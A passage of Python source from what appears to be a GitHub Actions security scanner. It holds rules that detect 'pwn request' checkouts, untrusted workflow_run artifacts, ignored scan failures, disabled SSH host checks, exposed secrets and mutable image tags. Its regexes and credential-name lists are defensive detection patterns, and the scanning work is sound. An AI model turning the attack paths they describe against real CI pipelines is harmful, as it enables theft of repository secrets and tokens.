    | github\.event\.pull_request\.head\.(?:sha|ref|repo\.full_name)
    | github\.event\.pull_request\.number
    | github\.event\.number
    | github\.event\.workflow_run\.head_(?:sha|branch|repository\.full_name)
    | refs/pull/
    """,
    re.X | re.I,
)

# Shell equivalents of the same thing.
_UNTRUSTED_FETCH_RE = re.compile(
    r"\bgh\s+pr\s+checkout\b|\bgit\s+(?:fetch|pull|checkout)\b[^\n]*\bpull/",
    re.I,
)


def rule_gha_pipe_004(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-004: a `pull_request_target` or `workflow_run` workflow
    checks out the pull request's own code.

    Both triggers run in the base repository's context: write token,
    secrets, and (for `pull_request_target`) no approval gate for forks.
    Checking out the PR head puts the contributor's code on that runner.
    Any later step that builds, installs or tests it runs that code with
    the base repository's credentials. This is the "pwn request" pattern.
    """
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.PRIVILEGED_TRIGGER.iso),
        soc2=["CC6.1", "CC6.6"],
        nist=list(controls.PRIVILEGED_TRIGGER.nist),
    )

    triggers = [e for e in ("pull_request_target", "workflow_run") if wf.has_event(e)]
    if not triggers:
        return findings
    trigger = triggers[0]

    def emit(job: Job, index: int, evidence: str) -> None:
        findings.append(Finding(
            id=_finding_id("GHA-PIPE-004"),
            rule_id="GHA-PIPE-004",
            name="Untrusted Code Checkout in Privileged Workflow",
            description=(
                f"Step {index} of job `{job.id}` fetches the pull request's "
                f"own code inside a `{trigger}` workflow. That trigger runs "
                "with the base repository's token and secrets. Every later "
                "step that builds, installs or tests the checked-out tree "
                "executes contributor-controlled code with those credentials."
            ),
            severity=Severity.CRITICAL,
            category=Category.PIPELINE_INTEGRITY,
            location=f"jobs.{job.id}.steps[{index}]",
            evidence=evidence[:200],
            remediation=(
                "Split the work in two. Build and test the PR in a "
                "`pull_request` workflow (read-only token, no secrets), then "
                "do the privileged part (comment, label, publish) in a "
                "separate workflow that never checks out or runs the PR's "
                "code. If the privileged workflow must read PR files, check "
                "them out into a separate directory and treat them as data."
            ),
            compliance=compliance,
        ))

    for job in wf.jobs:
        for i, step in enumerate(job.steps):
            if step.uses and "actions/checkout" in step.uses.lower():
                for key in ("ref", "repository"):
                    value = step.with_inputs.get(key)
                    if isinstance(value, str) and _UNTRUSTED_REF_RE.search(
                        _normalise_expr(value)
                    ):
                        emit(job, i, f"uses: {step.uses}, {key}: {value}")
                        break
            elif isinstance(step.run, str):
                for line in step.script_lines():
                    if _UNTRUSTED_FETCH_RE.search(line):
                        emit(job, i, line.strip())
                        break

    return findings


# ---------------------------------------------------------------------------
# GHA-PIPE-005: workflow_run trigger
# ---------------------------------------------------------------------------

_ARTIFACT_DOWNLOAD_RE = re.compile(r"download-artifact", re.I)
_ARTIFACT_DOWNLOAD_CLI_RE = re.compile(r"\bgh\s+run\s+download\b", re.I)


def rule_gha_pipe_005(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-005: workflow triggers on `workflow_run`.

    A `workflow_run` workflow runs in the base repository with a write
    token and secrets, after another workflow finishes. If the upstream
    workflow can be started by a fork pull request, everything it produced
    (artifacts, branch name, commit message) is attacker-controlled input
    to this privileged one. Downloading and then using the upstream run's
    artifacts is the usual way this goes wrong.
    """
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.PRIVILEGED_TRIGGER.iso),
        soc2=["CC6.1", "CC6.6"],
        nist=list(controls.PRIVILEGED_TRIGGER.nist),
    )

    if not wf.has_event("workflow_run"):
        return findings

    downloads: List[str] = []
    for job in wf.jobs:
        for i, step in enumerate(job.steps):
            if step.uses and _ARTIFACT_DOWNLOAD_RE.search(step.uses):
                downloads.append(f"jobs.{job.id}.steps[{i}]")
            elif isinstance(step.run, str) and _ARTIFACT_DOWNLOAD_CLI_RE.search(step.run):
                downloads.append(f"jobs.{job.id}.steps[{i}]")

    if downloads:
        detail = (
            "This workflow also downloads artifacts from the triggering run "
            f"({', '.join(downloads)}). Their contents are whatever the "
            "upstream run produced, so treat them as untrusted: never "
            "execute them, and validate anything read from them."
        )
        evidence = f"on: workflow_run; artifact download at {downloads[0]}"
    else:
        detail = "No artifact download from the triggering run was detected."
        evidence = "on: contains workflow_run"

    findings.append(Finding(
        id=_finding_id("GHA-PIPE-005"),
        rule_id="GHA-PIPE-005",
        name="Privileged workflow_run Trigger",
        description=(
            "Workflow triggers on `workflow_run`, which runs in the base "
            "repository with a write token and secrets once another workflow "
            "completes. If that upstream workflow accepts fork pull requests, "
            "its outputs are attacker-controlled input here. " + detail
        ),
        severity=Severity.HIGH,
        category=Category.PIPELINE_INTEGRITY,
        location="on.workflow_run",
        evidence=evidence,
        remediation=(
            "Confirm the upstream workflow cannot be started from a fork, or "
            "gate every job on `github.event.workflow_run.event != "
            "'pull_request'` (or on `head_repository.full_name == "
            "github.repository`). Treat downloaded artifacts as data: extract "
            "to a scratch directory, validate the fields you read, and never "
            "run files from them. Grant the job only the permissions it needs."
        ),
        compliance=compliance,
    ))

    return findings


# ---------------------------------------------------------------------------
# GHA-PIPE-006 / GHA-PIPE-007: a scan or test whose failure is ignored
# ---------------------------------------------------------------------------

# Actions whose job is to stop a workflow when they find something.
_SCAN_ACTION_RE = re.compile(
    r"(?:trivy-action|anchore/scan-action|snyk/actions|semgrep|gitleaks|trufflehog|"
    r"checkov|kics|tfsec|terrascan|gosec|bandit|zizmor|osv-scanner|"
    r"dependency-review-action|dependency-check)",
    re.I,
)


def _step_check_kinds(step: Step, location: str, scripts: ScriptFacts) -> set:
    """Which kinds of check ("scan", "test") a step runs."""
    kinds = scripts.kinds_at(location)
    if step.uses and _SCAN_ACTION_RE.search(step.uses):
        kinds.add("scan")
    return kinds


def _failure_is_read_later(job: Job, index: int) -> bool:
    """True when a later step of the job reads the outcome of step
    `index` (`steps.<id>.outcome` or `.conclusion`). The step is let
    through so that later steps can run, and the job fails afterwards:
    `continue-on-error` then delays the failure and does not hide it."""
    step_id = job.steps[index].id
    if not step_id:
        return False
    reads = re.compile(
        r"steps\s*\.\s*" + re.escape(step_id) + r"\s*\.\s*(?:outcome|conclusion)\b"
    )
    return any(
        reads.search(f"{later.if_condition or ''} {later.run or ''}")
        for later in job.steps[index + 1:]
    )


def _uploads_sarif(job: Job) -> bool:
    return any(s.uses and "codeql-action/upload-sarif" in s.uses.lower() for s in job.steps)


def _writes_sarif(step: Step) -> bool:
    text = (step.run or "") + " " + " ".join(str(v) for v in step.with_inputs.values())
    return "sarif" in text.lower()


def _ignored_checks(wf: Workflow, kind: str) -> List[tuple[str, str, str, str]]:
    """`(location, evidence, how, fix)` for each scan or test (`kind`)
    whose failure does not stop the workflow. `continue-on-error` counts
    only when it is the literal `true`; an expression is not known until
    the run."""
    out: List[tuple[str, str, str, str]] = []
    scripts = script_facts(wf)
    setting = "continue-on-error: true"
    for job in wf.jobs:
        job_kinds: set = set()
        # A scan step that writes SARIF, in a job that uploads SARIF to
        # GitHub code scanning, is allowed to fail on purpose: the result
        # is not thrown away, it is handed to code scanning, and the stop
        # (if there is one) is a branch rule on code-scanning alerts. The
        # workflow file cannot show whether that rule exists.
        to_code_scanning = kind == "scan" and _uploads_sarif(job)
        for i, step in enumerate(job.steps):
            location = _step_location(job, i)
            kinds = _step_check_kinds(step, location, scripts)
            if to_code_scanning and _writes_sarif(step):
                continue
            job_kinds |= kinds
            if kind in kinds and step.ignores_failure() and not _failure_is_read_later(job, i):
                how, fix = text.by_setting(setting, "step", text.GITHUB)
                # Two steps of one job can carry the same setting. The
                # step name tells them apart; `steps[3]` counts from zero.
                named = f' (step "{step.name}")' if step.name else ""
                out.append((location, f"{setting}{named}"[:200], how, fix))
            for _, line, facts in scripts.at(location):
                for found_kind, mask in facts.masked:
                    if found_kind == kind:
                        how, fix = text.by_mask(mask)
                        out.append((location, line[:200], how, fix))
        if kind in job_kinds and job.ignores_failure():
            how, fix = text.by_setting(setting, "job", text.GITHUB)
            out.append((f"jobs.{job.id}", f"{setting} (job)", how, fix))
    return out


def rule_gha_pipe_006(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-006: a security scan whose failure does not stop the workflow.

    Not reported: a scan step that writes SARIF in a job that uploads
    SARIF to code scanning (see `_ignored_checks`)."""
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.SCAN_NOT_ENFORCED.iso),
        soc2=["CC7.1", "CC8.1"],
        nist=list(controls.SCAN_NOT_ENFORCED.nist),
    )
    for location, evidence, how, fix in _ignored_checks(wf, "scan"):
        name, description, remediation = text.ignored_check(
            "scan", location, how, fix, text.GITHUB,
        )
        findings.append(Finding(
            id=_finding_id("GHA-PIPE-006"),
            rule_id="GHA-PIPE-006",
            name=name,
            description=description,
            severity=Severity.MEDIUM,
            category=Category.PIPELINE_INTEGRITY,
            location=location,
            evidence=evidence,
            remediation=remediation,
            compliance=compliance,
        ))
    return findings


def rule_gha_pipe_007(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-007: a test whose failure does not stop the workflow."""
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.TEST_NOT_ENFORCED.iso),
        soc2=["CC8.1"],
        nist=list(controls.TEST_NOT_ENFORCED.nist),
    )
    for location, evidence, how, fix in _ignored_checks(wf, "test"):
        name, description, remediation = text.ignored_check(
            "test", location, how, fix, text.GITHUB,
        )
        findings.append(Finding(
            id=_finding_id("GHA-PIPE-007"),
            rule_id="GHA-PIPE-007",
            name=name,
            description=description,
            severity=Severity.LOW,
            category=Category.PIPELINE_INTEGRITY,
            location=location,
            evidence=evidence,
            remediation=remediation,
            compliance=compliance,
        ))
    return findings


# ---------------------------------------------------------------------------
# GHA-PIPE-008: SSH with the host key check turned off
# ---------------------------------------------------------------------------

def rule_gha_pipe_008(wf: Workflow) -> List[Finding]:
    """GHA-PIPE-008: SSH with the host key check turned off, in a `run:`
    script or in an `env:` block."""
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.HOST_NOT_VERIFIED.iso),
        soc2=["CC6.6", "CC6.7"],
        nist=list(controls.HOST_NOT_VERIFIED.nist),
    )

    def report(location: str, setting: str, evidence: str) -> None:
        name, description, remediation = text.ssh_no_host_check(setting, text.GITHUB)
        findings.append(Finding(
            id=_finding_id("GHA-PIPE-008"),
            rule_id="GHA-PIPE-008",
            name=name,
            description=description,
            severity=Severity.MEDIUM,
            category=Category.PIPELINE_INTEGRITY,
            location=location,
            evidence=evidence[:200],
            remediation=remediation,
            compliance=compliance,
        ))

    for location, line, facts in script_facts(wf).lines:
        if facts.ssh_no_host_check:
            report(location, facts.ssh_no_host_check, line)
    # The same setting can be given once in an `env:` block and never
    # appear in a script: `ANSIBLE_HOST_KEY_CHECKING: "False"`, or a
    # `GIT_SSH_COMMAND` that carries the option.
    scopes = [("env", wf.env)]
    for job in wf.jobs:
        scopes.append((f"jobs.{job.id}.env", job.env))
        scopes += [(f"{_step_location(job, i)}.env", step.env) for i, step in enumerate(job.steps)]
    for location, env in scopes:
        for key, value in (env or {}).items():
            setting = ssh_host_check_disabled(f"{key}={value}")
            if setting:
                report(location, setting, f"{key}: {value}")
    return findings


# ---------------------------------------------------------------------------
# GHA-IAM-007: Registry password on the command line
# ---------------------------------------------------------------------------

def rule_gha_iam_007(wf: Workflow) -> List[Finding]:
    """GHA-IAM-007: registry login with the password as an argument.

    Medium for a password from a secret, Low for the job's own token
    (`secrets.GITHUB_TOKEN` written in the command), Critical for a
    password written in the file. A login to a registry on `localhost` is
    not reported."""
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.SECRET.iso),
        soc2=["CC6.1", "CC6.7"],
        nist=list(controls.SECRET.nist),
    )
    for location, _, facts in script_facts(wf).lines:
        if not facts.password:
            continue
        name, severity, description, remediation = text.registry_password(
            facts.password, text.GITHUB,
        )
        findings.append(Finding(
            id=_finding_id("GHA-IAM-007"),
            rule_id="GHA-IAM-007",
            name=name,
            description=description,
            severity=severity,
            category=Category.IDENTITY_ACCESS,
            location=location,
            evidence=facts.password.evidence,
            remediation=remediation,
            compliance=compliance,
        ))
    return findings


# ---------------------------------------------------------------------------
# GHA-IAM-008: Secret given to every job
# ---------------------------------------------------------------------------

_SECRET_REF_RE = re.compile(r"\bsecrets\s*(?:\.\s*|\[\s*['\"])([A-Za-z_][A-Za-z0-9_]*)")
# `${{ toJSON(secrets) }}`: every secret of the repository at once.
_ALL_SECRETS_RE = re.compile(r"\$\{\{[^}]*\btoJSON\s*\(\s*secrets\s*\)", re.I)

# Names of keys that stay valid until someone changes them. Short-lived
# credentials from OpenID Connect replace all of these.
_LONG_LIVED_CLOUD_KEY_RE = re.compile(
    r"^(?:AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY|AZURE_CLIENT_SECRET|AZURE_CREDENTIALS|"
    r"ARM_CLIENT_SECRET|GOOGLE_CREDENTIALS|GOOGLE_APPLICATION_CREDENTIALS|GCP_SA_KEY|"
    r"GCP_CREDENTIALS|GCLOUD_SERVICE_KEY|DIGITALOCEAN_ACCESS_TOKEN)$",
    re.I,
)


def rule_gha_iam_008(wf: Workflow) -> List[Finding]:
    """GHA-IAM-008: secrets set in the workflow-level `env:` block.

    Workflow-level `env:` reaches every job and every step, including
    third-party actions. A secret belongs on the step that uses it. One
    finding for the block, with the names it sets. `GITHUB_TOKEN` is not
    reported: every job has it already. A workflow with one job is not
    reported: workflow level and job level are then the same scope."""
    if len(wf.jobs) < 2:
        return []
    keys = [
        key for key, value in wf.env.items()
        if _ALL_SECRETS_RE.search(str(value))
        or any(name != "GITHUB_TOKEN" for name in _SECRET_REF_RE.findall(str(value)))
    ]
    if not keys:
        return []
    compliance = ComplianceMapping(
        iso_27001=list(controls.PERMISSIONS.iso),
        soc2=["CC6.1", "CC6.3"],
        nist=list(controls.PERMISSIONS.nist),
    )
    long_lived = [key for key in keys if _LONG_LIVED_CLOUD_KEY_RE.match(key)]
    listed = ", ".join(f"`{key}`" for key in keys)
    return [Finding(
        id=_finding_id("GHA-IAM-008"),
        rule_id="GHA-IAM-008",
        name="Secret Given to Every Job",
        description=(
            f"The workflow-level `env:` block sets {listed} from secrets, so "
            f"each of the {len(wf.jobs)} jobs, and each action and tool that "
            "a job runs, can read them. A job that is taken over (through a "
            "build script or a third-party action) then holds a secret that "
            "it never needed."
            + (" " + ", ".join(f"`{key}`" for key in long_lived)
               + (" is a long-lived cloud key: it stays" if len(long_lived) == 1
                  else " are long-lived cloud keys: they stay")
               + " valid until someone changes it." if long_lived else "")
        ),
        severity=Severity.MEDIUM,
        category=Category.IDENTITY_ACCESS,
        location="env",
        evidence=("env: " + ", ".join(keys))[:200],
        remediation=(
            "Move each one to the `env:` of the step, or the job, that uses "
            "it."
            + (" Better, stop storing the cloud key: use OpenID Connect "
               "(`permissions: id-token: write` and the cloud provider's "
               "login action) to get credentials that last for one job."
               if long_lived else "")
        ),
        compliance=compliance,
    )]


# ---------------------------------------------------------------------------
# GHA-ART-001: Image pushed with a mutable tag only
# ---------------------------------------------------------------------------

def _action_pushes(wf: Workflow) -> List[tuple]:
    """Pushes made by `docker/build-push-action`, from its `tags:` input."""
    out: List[tuple] = []
    for job in wf.jobs:
        for i, step in enumerate(job.steps):
            if not step.uses or "docker/build-push-action" not in step.uses.lower():
                continue
            push = step.with_inputs.get("push")
            pushes = push not in (None, False) and str(push).strip().lower() not in ("", "false")
            # `outputs: type=registry` pushes too, with no `push: true`.
            outputs = str(step.with_inputs.get("outputs") or "").replace(" ", "").lower()
            if not pushes and "type=registry" not in outputs and "push=true" not in outputs:
                continue
            tags = step.with_inputs.get("tags")
            refs = tags if isinstance(tags, list) else re.split(r"[,\n]", str(tags or ""))
            for ref in refs:
                ref = "" if ref is None else str(ref).strip()
                if ref:
                    out.append((
                        _step_location(job, i),
                        f"uses: {step.uses}, tags: {ref}"[:200],
                        pushed_image_from_ref(ref),
                    ))
    return out


def rule_gha_art_001(wf: Workflow) -> List[Finding]:
    """GHA-ART-001: an image that is only ever pushed with a mutable tag."""
    findings: List[Finding] = []
    compliance = ComplianceMapping(
        iso_27001=list(controls.MUTABLE_RELEASE_TAG.iso),
        soc2=["CC8.1"],
        nist=list(controls.MUTABLE_RELEASE_TAG.nist),
    )
    pushes = [
        (location, line[:200], image)
        for location, line, facts in script_facts(wf).lines
        for image in facts.pushes
    ] + _action_pushes(wf)
    for location, evidence, image in mutable_only(pushes, MUTABLE_TAGS, wf.env):
        name, description, remediation = text.mutable_tag_only(image, text.GITHUB)
        findings.append(Finding(
            id=_finding_id("GHA-ART-001"),
            rule_id="GHA-ART-001",
            name=name,
            description=description,
            severity=Severity.MEDIUM,
            category=Category.ARTIFACT_HANDLING,
            location=location,
            evidence=evidence,
            remediation=remediation,
            compliance=compliance,
        ))
    return findings


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------

GHA_RULES: List[GHARuleFunc] = [
    rule_gha_pipe_001,
    rule_gha_pipe_002,
    rule_gha_pipe_003,
    rule_gha_pipe_004,
    rule_gha_pipe_005,
    rule_gha_pipe_006,
    rule_gha_pipe_007,
    rule_gha_pipe_008,
    rule_gha_iam_001,
    rule_gha_iam_004,
    rule_gha_iam_005,
    rule_gha_iam_006,
    rule_gha_iam_007,
    rule_gha_iam_008,
    rule_gha_run_002,
    rule_gha_run_003,
    rule_gha_art_001,
    rule_gha_dep_001,
    rule_gha_sc_001,
    rule_gha_sc_002,
    rule_gha_sc_003,
]
